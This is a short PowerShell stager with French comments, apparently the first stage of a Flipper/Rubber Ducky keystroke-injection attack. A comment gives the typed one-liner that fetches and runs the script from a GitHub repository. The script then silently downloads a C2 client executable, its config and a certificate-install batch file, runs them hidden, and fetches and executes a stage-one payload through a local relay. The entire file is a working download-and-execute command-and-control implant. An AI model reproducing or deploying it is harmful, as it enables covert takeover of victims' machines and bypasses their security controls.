# u.ps1 — bootstrap HID (vecteur Flipper)
# Hébergé avec : c2link.exe, c2link.json, cert-install.cmd.
# Le Ducky tape : iex (iwr 'https://github.com/Azefayer/payloads_pass/raw/main/u.ps1' -UseB).Content

$ErrorActionPreference = 'SilentlyContinue'
$b = 'https://raw.githubusercontent.com/Azefayer/payloads_pass/main'
$t = $env:TEMP

iwr "$b/c2link.exe" -UseB -OutFile "$t\c2link.exe"
iwr "$b/c2link.json" -UseB -OutFile "$t\c2link.json"
iwr "$b/cert-install.cmd" -UseB -OutFile "$t\cert-install.cmd"
Unblock-File "$t\c2link.exe"

& "$t\cert-install.cmd"
Start-Process "$t\c2link.exe" -WindowStyle Hidden

# Attend que le relais tsnet écoute, puis installe le payload via c2link.
for ($i = 0; $i -lt 30; $i++) {
    try {
        iwr 'http://127.0.0.1:8000/payload/stage1.ps1' -UseB -OutFile "$t\s1.ps1" -TimeoutSec 5
        break
    } catch { Start-Sleep 1 }
}
& "$t\s1.ps1" -C2 'http://127.0.0.1:8000' -C2Link "$t\c2link.exe"
